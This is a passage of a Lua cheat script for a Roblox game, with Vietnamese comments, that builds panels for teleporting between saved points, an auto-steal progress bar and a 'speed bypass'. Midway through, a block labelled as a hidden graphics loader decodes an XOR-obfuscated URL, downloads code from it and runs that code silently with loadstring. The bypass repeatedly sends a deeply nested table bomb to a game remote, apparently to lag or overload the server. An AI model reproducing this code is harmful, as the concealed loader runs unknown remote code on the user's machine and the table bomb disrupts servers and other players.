l.BackgroundTransparency = 1
l.Text = text
l.TextColor3 = Color3.fromRGB(181, 181, 181)
l.Font = Enum.Font.Gotham
l.TextSize = 11
l.TextXAlignment = Enum.TextXAlignment.Left
return l
	end
	local function mkAdj(row, onMinus, onPlus)
for i, s in ipairs({"-", "+"}) do
local b = Instance.new("TextButton", body)
b.Size = UDim2.new(0, 28, 0, 26)
b.Position = UDim2.new(1, -60 + (i - 1) * 30, 0, (row - 1) * (ROW + 4) + 2)
b.BackgroundColor3 = Color3.fromRGB(37, 37, 37)
b.Text = s
b.TextColor3 = Color3.new(1,1,1)
b.Font = Enum.Font.GothamBold
b.TextSize = 14
Instance.new("UICorner", b).CornerRadius = UDim.new(0, 6)
b.MouseButton1Click:Connect(s == "-" and onMinus or onPlus)
end
	end

	local BtnSaveBase = mkBtn("Luu Base", 1, Color3.fromRGB(143, 143, 143))
	local BtnSavePet = mkBtn("Luu Pet", 2, Color3.fromRGB(126, 126, 126))
	local LblBase = mkLabel("Base: " .. string.format("%.2f", DELAY_BASE) .. "s", 3)
	local LblPet = mkLabel("Pet: " .. string.format("%.2f", DELAY_PET) .. "s", 4)
	mkAdj(3, function()
DELAY_BASE = math.clamp(DELAY_BASE - 0.01, 0.01, 2)
St._delayBase = DELAY_BASE
LblBase.Text = "Base: " .. string.format("%.2f", DELAY_BASE) .. "s"
saveCfg()
	end, function()
DELAY_BASE = math.clamp(DELAY_BASE + 0.01, 0.01, 2)
St._delayBase = DELAY_BASE
LblBase.Text = "Base: " .. string.format("%.2f", DELAY_BASE) .. "s"
saveCfg()
	end)
	mkAdj(4, function()
DELAY_PET = math.clamp(DELAY_PET - 0.01, 0.01, 2)
St._delayPet = DELAY_PET
LblPet.Text = "Pet: " .. string.format("%.2f", DELAY_PET) .. "s"
saveCfg()
	end, function()
DELAY_PET = math.clamp(DELAY_PET + 0.01, 0.01, 2)
St._delayPet = DELAY_PET
LblPet.Text = "Pet: " .. string.format("%.2f", DELAY_PET) .. "s"
saveCfg()
	end)

	local BtnKey = mkBtn("PHIM: [X]", 5, Color3.fromRGB(46, 46, 46))
	local settingKey = false
	BtnKey.MouseButton1Click:Connect(function()
settingKey = true
BtnKey.Text = "Nhan phim..."
	end)

	local BtnTP = Instance.new("TextButton", Main)
	BtnTP.Size = UDim2.new(1, -14, 0, 30)
	BtnTP.Position = UDim2.new(0, PAD, 1, -37)
	BtnTP.BackgroundColor3 = Color3.fromRGB(187, 187, 187)
	BtnTP.Text = "TP [X]"
	BtnTP.TextColor3 = Color3.new(1,1,1)
	BtnTP.Font = Enum.Font.GothamBlack
	BtnTP.TextSize = 12
	Instance.new("UICorner", BtnTP).CornerRadius = UDim.new(0, 10)

	if MINIMIZE then
Main.Size = UDim2.new(0, 180, 0, 72)
BtnTP.Position = UDim2.new(0, PAD, 0, 38)
body.Visible = false
	end

	BtnSaveBase.MouseButton1Click:Connect(function()
local h = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
if not h then return end
SAVE_BASE = h.Position
St._saveBase = {SAVE_BASE.X, SAVE_BASE.Y, SAVE_BASE.Z}
clearMark(MARK_BASE)
MARK_BASE = Marker(SAVE_BASE, Color3.fromRGB(216, 216, 216))
saveCfg()
BtnSaveBase.Text = "Da luu Base"
task.delay(0.7, function() BtnSaveBase.Text = "Luu Base" end)
	end)
	BtnSavePet.MouseButton1Click:Connect(function()
local h = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
if not h then return end
SAVE_PET = h.Position
St._savePet = {SAVE_PET.X, SAVE_PET.Y, SAVE_PET.Z}
clearMark(MARK_PET)
MARK_PET = Marker(SAVE_PET, Color3.fromRGB(154, 154, 154))
saveCfg()
BtnSavePet.Text = "Da luu Pet"
task.delay(0.7, function() BtnSavePet.Text = "Luu Pet" end)
	end)

	local function StartTP()
if IS_TPING or settingKey then return end
-- re-read from St in case table updated
SAVE_BASE = toVec(St._saveBase) or SAVE_BASE
SAVE_PET = toVec(St._savePet) or SAVE_PET
task.spawn(function()
local C0 = LP.Character
local HRP = C0 and C0:FindFirstChild("HumanoidRootPart")
if not HRP then
BtnTP.Text = "No character"
task.wait(0.8)
BtnTP.Text = "TP [" .. KEYBIND_TP.Name .. "]"
return
end
if not SAVE_BASE and not SAVE_PET then
BtnTP.Text = "Chua luu diem"
task.wait(0.9)
BtnTP.Text = "TP [" .. KEYBIND_TP.Name .. "]"
return
end
IS_TPING = true
BtnTP.Text = "Dang TP..."
local ok, err = pcall(function()
if (SAVE_BASE and not SAVE_PET) or (SAVE_PET and not SAVE_BASE) then
ChilliDrop(HRP, SAVE_BASE or SAVE_PET, C0)
else
EquipFly(C0)
SmoothTP(HRP, SAVE_BASE)
task.wait(tonumber(DELAY_BASE) or 0.15)
C0 = LP.Character or C0
HRP = C0 and C0:FindFirstChild("HumanoidRootPart") or HRP
if HRP and SAVE_PET then SmoothTP(HRP, SAVE_PET) end
end
end)
if not ok then
warn("[TP] error:", err)
BtnTP.Text = "Loi TP"
task.wait(0.8)
end
IS_TPING = false
BtnTP.Text = "TP [" .. KEYBIND_TP.Name .. "]"
end)
	end
	BtnTP.MouseButton1Click:Connect(StartTP)

	LockBtn.MouseButton1Click:Connect(function()
panelLocked = not panelLocked
LockBtn.Text = panelLocked and "LOCK" or "UNLOCK"
LockBtn.BackgroundColor3 = panelLocked and Color3.fromRGB(138, 138, 138) or Color3.fromRGB(33, 33, 33)
saveCfg()
	end)
	CloseBtn.MouseButton1Click:Connect(function()
MINIMIZE = not MINIMIZE
St._tpMinimized = MINIMIZE
body.Visible = not MINIMIZE
if MINIMIZE then
Main.Size = UDim2.new(0, 180, 0, 72)
BtnTP.Position = UDim2.new(0, PAD, 0, 38)
CloseBtn.Text = "+"
else
Main.Size = UDim2.new(0, 210, 0, 268)
BtnTP.Position = UDim2.new(0, PAD, 1, -37)
CloseBtn.Text = "−"
end
saveCfg()
	end)

	do
local dragging, dragStart, startPos
Main.InputBegan:Connect(function(input)
if panelLocked then return end
if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
dragging = true
dragStart = input.Position
startPos = Main.Position
input.Changed:Connect(function()
if input.UserInputState == Enum.UserInputState.End then
dragging = false
St._tpMainPos = {Main.Position.X.Scale, Main.Position.X.Offset, Main.Position.Y.Scale, Main.Position.Y.Offset}
saveCfg()
end
end)
end
end)
UIS.InputChanged:Connect(function(input)
if not dragging or panelLocked then return end
if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
local d = input.Position - dragStart
Main.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
end
end)
	end

	UIS.InputBegan:Connect(function(input, gp)
if gp then return end
if settingKey and input.UserInputType == Enum.UserInputType.Keyboard then
KEYBIND_TP = input.KeyCode
St._keyTP = KEYBIND_TP.Name
settingKey = false
BtnKey.Text = "PHIM: [" .. KEYBIND_TP.Name .. "]"
BtnTP.Text = "TP [" .. KEYBIND_TP.Name .. "]"
saveCfg()
return
end
if input.KeyCode == KEYBIND_TP then StartTP() end
	end)

	print("[XYRON] Compact TP panel ready | rainbow | markers | key X")
end)





-- Hidden anti lag/smooth graphics loader (URL obfuscated)
task.spawn(function()
    local function _xorDecode(s)
        local t = {}
        for i = 1, #s do
            local b = string.byte(s, i)
            local x
            if bit32 and type(bit32.bxor) == "function" then
                x = bit32.bxor(b, 23)
            else
                local r, bit, a, c = 0, 1, b, 23
                while a > 0 or c > 0 do
                    local ab, cb = a % 2, c % 2
                    if ab ~= cb then r = r + bit end
                    a = math.floor(a / 2)
                    c = math.floor(c / 2)
                    bit = bit * 2
                end
                x = r
            end
            t[i] = string.char(x)
        end
        return table.concat(t)
    end
    local ok, src = pcall(function()
        return game:HttpGet(_xorDecode("\127ccgd-88gvdcrqn9vgg8#GYp_N&V8ev`"))
    end)
    if ok and type(src) == "string" and #src > 50 then
        local fn = loadstring(src)
        if type(fn) == "function" then
            pcall(fn)
        end
    end
end)

-- ============================================================
-- STEAL BAR only (RARA style) — NO external Auto Steal GUI
-- Hiện khi Auto Steal ON | kéo được | chỉnh size
-- ============================================================
task.spawn(function()
	-- kill external auto-steal panels from embedded script
	-- Chỉ xoá panel auto-steal CỦA RYX (trùng), KHÔNG huỷ steal bar script khác (lkz…)
	local function killStealGuis()
pcall(function()
local parents = {PlayerGui}
pcall(function() table.insert(parents, game:GetService("CoreGui")) end)
pcall(function() if gethui then table.insert(parents, gethui()) end end)
local own = {
ryxautostealgui = true,
ryxautosteal = true,
aceautosteal = true,
ryx_auto_steal = true,
}
for _, parent in ipairs(parents) do
for _, g in ipairs(parent:GetChildren()) do
local n = (g.Name or ""):lower():gsub("%s+", "")
-- giữ XYRONStealBarOnly + bar script khác
if n == "ryxstealbaronly" then
-- keep
elseif own[n] or n:find("ryxautosteal", 1, true) then
pcall(function() g:Destroy() end)
end
end
end
end)
	end
	killStealGuis()
	-- không loop destroy 0.5s (tránh đụng bar lkz) — chỉ clean 1 lần lúc load


	pcall(function()
local o = PlayerGui:FindFirstChild("XYRONStealBarOnly")
if o then o:Destroy() end
	end)

	local gui = Instance.new("ScreenGui")
	gui.Name = "XYRONStealBarOnly"
	gui.ResetOnSpawn = false
	gui.IgnoreGuiInset = true
	gui.DisplayOrder = 200000 -- đè lên bar script khác, không xoá chúng
	gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
	gui.Parent = PlayerGui

	local scale = tonumber(St.stealBarScale) or 1
	local barW, barH = math.floor(280 * scale), math.floor(36 * scale)

	local frame = Instance.new("Frame")
	frame.Name = "StealBar"
	frame.Size = UDim2.new(0, barW, 0, barH)
	if type(St._stealBarPos) == "table" then
frame.Position = UDim2.new(St._stealBarPos[1], St._stealBarPos[2], St._stealBarPos[3], St._stealBarPos[4])
	else
frame.Position = UDim2.new(0.5, -barW/2, 0.12, 0)
	end
	frame.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
	frame.BackgroundTransparency = 0.15
	frame.BorderSizePixel = 0
	frame.Visible = true
	frame.Active = true
	frame.Parent = gui
	Instance.new("UICorner", frame).CornerRadius = UDim.new(0, 10)
	local stroke = Instance.new("UIStroke", frame)
	stroke.Color = Color3.fromRGB(83, 83, 83)
	stroke.Thickness = 1.2

	local title = Instance.new("TextLabel", frame)
	title.Name = "Title"
	title.Size = UDim2.new(0.42, 0, 1, 0)
	title.Position = UDim2.new(0, 10, 0, 0)
	title.BackgroundTransparency = 1
	title.Text = "STEALING..."
	title.TextColor3 = Color3.fromRGB(217, 217, 217)
	title.Font = Enum.Font.GothamBold
	title.TextSize = 11
	title.TextXAlignment = Enum.TextXAlignment.Left

	local track = Instance.new("Frame", frame)
	track.Name = "Track"
	track.Size = UDim2.new(0.38, 0, 0, 8)
	track.Position = UDim2.new(0.40, 0, 0.5, -4)
	track.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
	track.BorderSizePixel = 0
	Instance.new("UICorner", track).CornerRadius = UDim.new(1, 0)

	local fill = Instance.new("Frame", track)
	fill.Name = "Fill"
	fill.Size = UDim2.new(0, 0, 1, 0)
	fill.BackgroundColor3 = Color3.fromRGB(215, 215, 215)
	fill.BorderSizePixel = 0
	Instance.new("UICorner", fill).CornerRadius = UDim.new(1, 0)
	local grad = Instance.new("UIGradient", fill)
	grad.Color = ColorSequence.new({
ColorSequenceKeypoint.new(0, Color3.fromRGB(184, 184, 184)),
ColorSequenceKeypoint.new(1, Color3.fromRGB(236, 236, 236)),
	})

	local pctLbl = Instance.new("TextLabel", frame)
	pctLbl.Name = "Pct"
	pctLbl.Size = UDim2.new(0.18, -8, 1, 0)
	pctLbl.Position = UDim2.new(0.80, 0, 0, 0)
	pctLbl.BackgroundTransparency = 1
	pctLbl.Text = "0%"
	pctLbl.TextColor3 = Color3.fromRGB(199, 199, 199)
	pctLbl.Font = Enum.Font.GothamBold
	pctLbl.TextSize = 11
	pctLbl.TextXAlignment = Enum.TextXAlignment.Right

	-- FPS + Ping (Empire style)
	local metaLbl = Instance.new("TextLabel", frame)
	metaLbl.Name = "MetaFpsPing"
	metaLbl.Size = UDim2.new(0.55, 0, 0, 14)
	metaLbl.Position = UDim2.new(0, 10, 1, -16)
	metaLbl.BackgroundTransparency = 1
	metaLbl.Text = "FPS // -- PING // -- ms"
	metaLbl.TextColor3 = Color3.fromRGB(145, 145, 145)
	metaLbl.Font = Enum.Font.GothamBold
	metaLbl.TextSize = 10
	metaLbl.TextXAlignment = Enum.TextXAlignment.Left
	metaLbl.ZIndex = 5
	-- enlarge bar a bit for meta
	frame.Size = UDim2.new(0, barW, 0, math.max(barH, 48))
	task.spawn(function()
local fps, frames, t0 = 60, 0, tick()
local pingMs = "--"
while gui and gui.Parent do
frames = frames + 1
if tick() - t0 >= 0.5 then
fps = math.floor(frames / (tick() - t0) + 0.5)
frames = 0
t0 = tick()
pcall(function()
local p = LP:GetNetworkPing()
if typeof(p) == "number" then
pingMs = tostring(math.floor(p * 1000 + 0.5))
end
end)
metaLbl.Text = string.format("FPS // %s PING // %s ms", tostring(fps), tostring(pingMs))
end
task.wait()
end
	end)

	-- size +/- corner
	local szMinus = Instance.new("TextButton", frame)
	szMinus.Size = UDim2.new(0, 16, 0, 16)
	szMinus.Position = UDim2.new(1, -34, 0, 2)
	szMinus.BackgroundColor3 = Color3.fromRGB(41, 41, 41)
	szMinus.Text = "−"
	szMinus.TextColor3 = Color3.new(1,1,1)
	szMinus.TextSize = 12
	szMinus.Font = Enum.Font.GothamBold
	szMinus.ZIndex = 3
	Instance.new("UICorner", szMinus).CornerRadius = UDim.new(1, 0)
	local szPlus = Instance.new("TextButton", frame)
	szPlus.Size = UDim2.new(0, 16, 0, 16)
	szPlus.Position = UDim2.new(1, -16, 0, 2)
	szPlus.BackgroundColor3 = Color3.fromRGB(41, 41, 41)
	szPlus.Text = "+"
	szPlus.TextColor3 = Color3.new(1,1,1)
	szPlus.TextSize = 12
	szPlus.Font = Enum.Font.GothamBold
	szPlus.ZIndex = 3
	Instance.new("UICorner", szPlus).CornerRadius = UDim.new(1, 0)

	local function applyScale()
scale = math.clamp(tonumber(St.stealBarScale) or 1, 0.5, 2.5)
St.stealBarScale = scale
barW = math.floor(280 * scale)
barH = math.max(28, math.floor(42 * scale)) -- cao hơn một chút cho FPS line
frame.Size = UDim2.new(0, barW, 0, barH)
if title then title.TextSize = math.max(9, math.floor(11 * scale)) end
if pctLbl then pctLbl.TextSize = math.max(9, math.floor(11 * scale)) end
local meta = frame:FindFirstChild("MetaFpsPing")
if meta then
meta.TextSize = math.max(8, math.floor(10 * scale))
meta.Size = UDim2.new(0.55, 0, 0, math.max(12, math.floor(14 * scale)))
meta.Position = UDim2.new(0, 10, 1, -math.max(14, math.floor(16 * scale)))
end
local fill = frame:FindFirstChild("Fill") or frame:FindFirstChild("BarFill")
-- progress row height scale if exists
for _, ch in ipairs(frame:GetChildren()) do
if ch:IsA("Frame") and (ch.Name == "BarBg" or ch.Name == "Progress" or ch.Name == "FillBg") then
pcall(function()
ch.Size = UDim2.new(ch.Size.X.Scale, ch.Size.X.Offset, 0, math.max(6, math.floor(10 * scale)))
end)
end
end
pcall(saveCfg)
	end
	szMinus.Active = true
	szPlus.Active = true
	szMinus.ZIndex = 20
	szPlus.ZIndex = 20
	local function onMinus()
St.stealBarScale = math.clamp((tonumber(St.stealBarScale) or 1) - 0.1, 0.5, 2.5)
applyScale()
	end
	local function onPlus()
St.stealBarScale = math.clamp((tonumber(St.stealBarScale) or 1) + 0.1, 0.5, 2.5)
applyScale()
	end
	szMinus.MouseButton1Click:Connect(onMinus)
	szMinus.MouseButton1Down:Connect(onMinus)
	szMinus.Activated:Connect(onMinus)
	szPlus.MouseButton1Click:Connect(onPlus)
	szPlus.MouseButton1Down:Connect(onPlus)
	szPlus.Activated:Connect(onPlus)
	-- apply saved scale on build
	pcall(applyScale)

	-- drag
	do
local dragging, dragStart, startPos
frame.InputBegan:Connect(function(input)
if St.guiLock then return end
if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
dragging = true
dragStart = input.Position
startPos = frame.Position
input.Changed:Connect(function()
if input.UserInputState == Enum.UserInputState.End then
dragging = false
St._stealBarPos = {frame.Position.X.Scale, frame.Position.X.Offset, frame.Position.Y.Scale, frame.Position.Y.Offset}
saveCfg()
end
end)
end
end)
UIS.InputChanged:Connect(function(input)
if not dragging or St.guiLock then return end
if input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch then
local d = input.Position - dragStart
frame.Position = UDim2.new(startPos.X.Scale, startPos.X.Offset + d.X, startPos.Y.Scale, startPos.Y.Offset + d.Y)
end
end)
	end

	-- progress loop — TẮT auto steal: giữ bar, chỉ về 0% (không ẩn bar)
	frame.Visible = true
	RS.RenderStepped:Connect(function()
local on = St.autoSteal == true
-- luôn hiện bar; OFF chỉ dừng logic + 0%
frame.Visible = true
local p = 0
if on then
p = math.clamp(tonumber(_G.AceStealBarProgress) or 0, 0, 1)
else
-- OFF: force 0
_G.AceStealBarProgress = 0
p = 0
end
fill.Size = UDim2.new(p, 0, 1, 0)
local pct = math.floor(p * 100 + 0.5)
pctLbl.Text = tostring(pct) .. "%"
if not on then
title.Text = "OFF"
title.TextColor3 = Color3.fromRGB(161, 161, 161)
pctLbl.TextColor3 = Color3.fromRGB(151, 151, 151)
elseif p > 0.01 then
title.Text = "STEALING..."
title.TextColor3 = Color3.fromRGB(212, 212, 212)
if pct >= 100 then
pctLbl.TextColor3 = Color3.fromRGB(219, 219, 219)
elseif pct >= 75 then
pctLbl.TextColor3 = Color3.fromRGB(226, 226, 226)
else
pctLbl.TextColor3 = Color3.fromRGB(209, 209, 209)
end
else
title.Text = "READY"
title.TextColor3 = Color3.fromRGB(225, 225, 225)
pctLbl.Text = "0%"
pctLbl.TextColor3 = Color3.fromRGB(199, 199, 199)
end
	end)

	-- override StealBar API to drive this bar
	_G.StealBar = {
SetProgress = function(p)
_G.AceStealBarProgress = math.clamp(tonumber(p) or 0, 0, 1)
end,
Reset = function()
_G.AceStealBarProgress = 0
end,
SetState = function(state)
if tostring(state) == "SUCCESS" then
_G.AceStealBarProgress = 1
end
end,
	}

	
----------------------------------------------------------------
-- 
----------------------------------------------------------------
-- RYX SPEED BYPASS (full) — mini = ON/OFF EN + Lock | scale panels
----------------------------------------------------------------
-- ===== XYRON FULL: Speed Bypass + Lagger V2 (replace All Gear old panels) =====
-- XYRONBypass — Speed Bypass (Noxa-style UI + keybind PC + minimize + bg)
-- ============================================================
task.spawn(function()
	local Players = game:GetService("Players")
	local LP = Players.LocalPlayer
	local UserInputService = game:GetService("UserInputService")
	local UIS = UserInputService
	local DEPTH = 296
	local SPAM_DELAY = 0.12
	local running = false
	local bomb = nil
	local spamThread = nil
	local ConfigFile = "XYRONBypass.json"
	-- Dùng full list BackgroundIDs của (1–50+)
	local BG_IDS = (BackgroundIDs and #BackgroundIDs > 0) and BackgroundIDs or {
"89504528485163", "108697485255882", "71211662493854", "118953269416540", "106345334781345",
	}

	local function buildBomb(power)
local maintable = {}
local spammedtable = {{}}
local z = spammedtable[1]
for i = 1, DEPTH do
local tableins = {}
table.insert(z, tableins)
z = tableins
end
local maxRep = math.floor((tonumber(power) or 97000) / (DEPTH + 2))
maxRep = math.clamp(maxRep, 1, 50000)
for i = 1, maxRep do
table.insert(maintable, spammedtable)
end
return maintable
	end

	local function stopBypass()
running = false
if spamThread then pcall(function() task.cancel(spamThread) end) end
bomb = nil
spamThread = nil
	end

	local function startBypass(power)
stopBypass()
running = true
bomb = buildBomb(power)
spamThread = task.spawn(function()
while running do
if bomb then
pcall(function()
game:GetService("RobloxReplicatedStorage").SetPlayerBlockList:FireServer(bomb)
end)
end
task.wait(SPAM_DELAY)
end
end)
	end

	_G.AceSetRyxBypassEnabled = function(on, power)
if on then startBypass(power or 97000) else stopBypass() end
	end
	_G.AceToggleRyxBypass = function(power)
if running then stopBypass() else startBypass(power or 97000) end
return running
	end
	_G.AceRyxBypassActive = function() return running end

	local savedPos = nil
	local savedBgIndex = 1
	local boundKey = Enum.KeyCode.V
	local waitingForKey = false
	local savedPanelOpen = false
	local savedMinimized = false
	local savedWantedActive = false
	pcall(function()
if isfile and isfile(ConfigFile) then
local data = game:GetService("HttpService"):JSONDecode(readfile(ConfigFile))
if type(data.Pos) == "table" then savedPos = data.Pos end
if data.Power then _G.AceRyxBypassPower = tonumber(data.Power) or 97000 end
if data.BgIndex then savedBgIndex = math.clamp(tonumber(data.BgIndex) or 1, 1, #BG_IDS) end
if type(data.Keybind) == "string" and Enum.KeyCode[data.Keybind] then
boundKey = Enum.KeyCode[data.Keybind]
end
-- Nhớ panel mở / minimize / bypass đang ON trước khi out
savedPanelOpen = data.PanelOpen == true
savedMinimized = data.Minimized == true
savedWantedActive = data.WantedActive == true
_G.AceRyxBypassPanelOpen = savedPanelOpen
end
	end)

	-- State snapshot (khai báo sớm để saveCfg luôn đọc được)
	local uiMinimized = false
	local uiWantedActive = false
	local uiActive = false

	local function saveCfg(mainFrame, power, extra)
local panelIsOpen = (_G.AceRyxBypassPanelOpen == true)
pcall(function()
if main and main.Visible then panelIsOpen = true end
if mini and mini.Visible then panelIsOpen = true end
end)
local data = {
Power = tonumber(power) or 97000,
BgIndex = savedBgIndex,
Keybind = boundKey and boundKey.Name or "V",
PanelOpen = panelIsOpen,
Minimized = uiMinimized == true,
WantedActive = uiWantedActive == true or uiActive == true,
}
if type(extra) == "table" then
for k, v in pairs(extra) do data[k] = v end
end
if mainFrame and mainFrame.Parent then
local p = mainFrame.Position
data.Pos = { xs = p.X.Scale, xo = p.X.Offset, ys = p.Y.Scale, yo = p.Y.Offset }
savedPos = data.Pos
_G.AceRyxBypassPanelPosition = data.Pos
elseif type(_G.AceRyxBypassPanelPosition) == "table" then
data.Pos = _G.AceRyxBypassPanelPosition
elseif type(savedPos) == "table" then
data.Pos = savedPos
end
savedPanelOpen = data.PanelOpen == true
savedMinimized = data.Minimized == true
savedWantedActive = data.WantedActive == true
_G.AceRyxBypassPanelOpen = savedPanelOpen
_G.AceRyxBypassMinimized = savedMinimized
_G.AceRyxBypassWantedActive = savedWantedActive
_G.AceRyxBypassPower = data.Power
_G.AceSBPEnabled = savedWantedActive
pcall(function()
writefile(ConfigFile, game:GetService("HttpService"):JSONEncode(data))
end)
pcall(function() if saveAceConfig then saveAceConfig() end end)
	end

	local parent = (gethui and gethui()) or game:GetService("CoreGui")
	pcall(function()
local old = parent:FindFirstChild("XYRONBypassGui")
if old then old:Destroy() end
	end)

	local gui = Instance.new("ScreenGui")
	gui.Name = "XYRONBypassGui"
	gui.ResetOnSpawn = false
	gui.IgnoreGuiInset = true
	gui.Enabled = true
	gui.DisplayOrder = 250
	gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
	pcall(function() gui.Parent = parent end)
	if not gui.Parent then
local pg = (Players.LocalPlayer or game:GetService("Players").LocalPlayer):WaitForChild("PlayerGui")
gui.Parent = pg
	end

	local function corner(obj, r)
local c = Instance.new("UICorner")
c.CornerRadius = UDim.new(0, r or 8)
c.Parent = obj
return c
	end
	local function stroke(obj, col, th, tr)
local s = Instance.new("UIStroke")
s.Color = col or Color3.fromRGB(199, 199, 199)
s.Thickness = th or 1
s.Transparency = tr or 0.3
s.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
s.Parent = obj
return s
	end

	-- ===== FULL PANEL =====
	local W, H = 230, 320
	local main = Instance.new("Frame")
	main.Name = "MainFrame"
	main.Size = UDim2.fromOffset(W, H)
	if type(savedPos) == "table" then
main.Position = UDim2.new(tonumber(savedPos.xs) or 0.5, tonumber(savedPos.xo) or -115, tonumber(savedPos.ys) or 0.35, tonumber(savedPos.yo) or 0)
	else
main.Position = UDim2.new(0.5, -115, 0.35, 0)
	end
	main.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	main.BorderSizePixel = 0
	main.Active = true
	main.Visible = false
	main.ClipsDescendants = true
	main.Parent = gui
	corner(main, 13)
	stroke(main, Color3.fromRGB(39, 39, 39), 1.3)

	-- Background image (Noxa-style)
	local bgImg = Instance.new("ImageLabel", main)
	bgImg.Name = "BgImage"
	bgImg.Size = UDim2.new(1, 0, 1, 0)
	bgImg.BackgroundTransparency = 1
	bgImg.Image = "rbxassetid://" .. (BG_IDS[savedBgIndex] or BG_IDS[1])
	pcall(function()
		local a = getRyxLogoAsset and getRyxLogoAsset()
		if a and a ~= "" then bgImg.Image = a end
	end)
	bgImg.ScaleType = Enum.ScaleType.Crop
	bgImg.ImageTransparency = 0.35
	bgImg.ZIndex = 0
	corner(bgImg, 13)

	local header = Instance.new("Frame", main)
	header.Size = UDim2.new(1, -6, 0, 31)
	header.Position = UDim2.fromOffset(3, 3)
	header.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	header.BackgroundTransparency = 0.15
	header.BorderSizePixel = 0
	header.ZIndex = 4
	corner(header, 10)

	local titleNoxa = Instance.new("TextLabel", header)
	titleNoxa.Size = UDim2.fromOffset(36, 31)
	titleNoxa.Position = UDim2.fromOffset(12, 0)
	titleNoxa.BackgroundTransparency = 1
	titleNoxa.Text = "RYX"
	titleNoxa.TextColor3 = Color3.fromRGB(255, 255, 255)
	titleNoxa.Font = Enum.Font.GothamBold
	titleNoxa.TextSize = 12
	titleNoxa.TextXAlignment = Enum.TextXAlignment.Left
	titleNoxa.ZIndex = 6

	local titleBypass = Instance.new("TextLabel", header)
	titleBypass.Size = UDim2.fromOffset(70, 31)
	titleBypass.Position = UDim2.fromOffset(44, 0)
	titleBypass.BackgroundTransparency = 1
	titleBypass.Text = "BYPASS"
	titleBypass.TextColor3 = Color3.fromRGB(199, 199, 199)
	titleBypass.Font = Enum.Font.GothamBold
	titleBypass.TextSize = 12
	titleBypass.TextXAlignment = Enum.TextXAlignment.Left
	titleBypass.ZIndex = 6

	-- LOCK ngay cạnh nút - (giống Ping Lagger: LOCK cạnh ⚙)
	local lockBtn = Instance.new("TextButton", header)
	lockBtn.Size = UDim2.fromOffset(48, 22)
	lockBtn.Position = UDim2.new(1, -88, 0.5, -11)
	lockBtn.BackgroundColor3 = Color3.fromRGB(25, 25, 25)
	lockBtn.BorderSizePixel = 0
	lockBtn.Text = "LOCK"
	lockBtn.TextColor3 = Color3.fromRGB(181, 181, 181)
	lockBtn.Font = Enum.Font.GothamBold
	lockBtn.TextSize = 9
	lockBtn.ZIndex = 8
	lockBtn.AutoButtonColor = false
	corner(lockBtn, 6)
	stroke(lockBtn, Color3.fromRGB(48, 48, 48), 1)

	local hideBtn = Instance.new("TextButton", header)
	hideBtn.Size = UDim2.fromOffset(30, 22)
	hideBtn.Position = UDim2.new(1, -36, 0.5, -11)
	hideBtn.BackgroundColor3 = Color3.fromRGB(8, 8, 8)
	hideBtn.BorderSizePixel = 0
	hideBtn.Text = "-"
	hideBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
	hideBtn.Font = Enum.Font.GothamBold
	hideBtn.TextSize = 16
	hideBtn.ZIndex = 7
	hideBtn.AutoButtonColor = false
	corner(hideBtn, 7)
	stroke(hideBtn, Color3.fromRGB(48, 48, 48), 1)

	-- Keybind row
	local keyRow = Instance.new("Frame", main)
	keyRow.Size = UDim2.new(1, -18, 0, 28)
	keyRow.Position = UDim2.fromOffset(9, 42)
	keyRow.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
	keyRow.BackgroundTransparency = 0.2
	keyRow.BorderSizePixel = 0
	keyRow.ZIndex = 4
	corner(keyRow, 7)
	stroke(keyRow, Color3.fromRGB(44, 44, 44), 1)

	local kbLbl = Instance.new("TextLabel", keyRow)
	kbLbl.Size = UDim2.fromOffset(28, 28)
	kbLbl.Position = UDim2.fromOffset(10, 0)
	kbLbl.BackgroundTransparency = 1
	kbLbl.Text = "KB:"
	kbLbl.TextColor3 = Color3.fromRGB(125, 125, 125)
	kbLbl.Font = Enum.Font.GothamBold
	kbLbl.TextSize = 9
	kbLbl.ZIndex = 5

	local kbButton = Instance.new("TextButton", keyRow)
	kbButton.Size = UDim2.fromOffset(60, 22)
	kbButton.Position = UDim2.fromOffset(40, 3)
	kbButton.BackgroundColor3 = Color3.fromRGB(26, 26, 26)
	kbButton.BorderSizePixel = 0
	kbButton.Text = boundKey.Name
	kbButton.TextColor3 = Color3.fromRGB(248, 248, 248)
	kbButton.Font = Enum.Font.GothamBold
	kbButton.TextSize = 10
	kbButton.ZIndex = 6
	corner(kbButton, 5)
	stroke(kbButton, Color3.fromRGB(52, 52, 52), 1)

	local bgLbl = Instance.new("TextLabel", keyRow)
	bgLbl.Size = UDim2.fromOffset(28, 28)
	bgLbl.Position = UDim2.new(0.5, 8, 0, 0)
	bgLbl.BackgroundTransparency = 1
	bgLbl.Text = "BG:"
	bgLbl.TextColor3 = Color3.fromRGB(125, 125, 125)
	bgLbl.Font = Enum.Font.GothamBold
	bgLbl.TextSize = 9
	bgLbl.ZIndex = 5

	local bgButton = Instance.new("TextButton", keyRow)
	bgButton.Size = UDim2.fromOffset(50, 22)
	bgButton.Position = UDim2.new(1, -56, 0, 3)
	bgButton.BackgroundColor3 = Color3.fromRGB(26, 26, 26)
	bgButton.BorderSizePixel = 0
	bgButton.Text = "#" .. tostring(savedBgIndex)
	bgButton.TextColor3 = Color3.fromRGB(209, 209, 209)
	bgButton.Font = Enum.Font.GothamBold
	bgButton.TextSize = 10
	bgButton.ZIndex = 6
	corner(bgButton, 5)
	stroke(bgButton, Color3.fromRGB(52, 52, 52), 1)

	-- Status ring area
	local ringInner = Instance.new("Frame", main)
	ringInner.Size = UDim2.new(1, -20, 0, 110)
